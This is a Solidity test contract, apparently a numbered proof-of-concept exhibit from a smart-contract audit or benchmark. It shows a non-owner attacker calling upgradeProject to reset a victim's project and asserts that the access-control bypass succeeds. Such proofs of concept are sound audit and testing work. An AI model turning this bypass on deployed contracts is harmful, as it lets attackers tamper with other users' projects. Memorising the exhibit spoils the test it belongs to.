// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_348_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = bytes32(uint256(0x1234));
        _victimCreatesProject(victim, pid);

        // Attacker is neither owner nor project creator, yet resets the victim's project.
        assertTrue(attacker != blueprint.owner(), "attacker is owner");
        bool ok = _bypass(
            "attackerUpgradesVictimProject",
            address(blueprint),
            abi.encodeCall(BlueprintCore.upgradeProject, (pid))
        );
        assertTrue(ok, "bypass failed: upgradeProject should be owner-restricted");
    }

    function _victimCreatesProject(address victim, bytes32 pid) private {
        vm.prank(victim);
        bytes32 reqId = blueprint.createProjectIDAndProposalRequest(
            pid, "base64RecParam", "https://server.example"
        );
        assertTrue(reqId != bytes32(0), "victim setup failed");
        assertEq(blueprint.getLatestProposalRequestID(victim), reqId, "proposal request not recorded");
    }
}
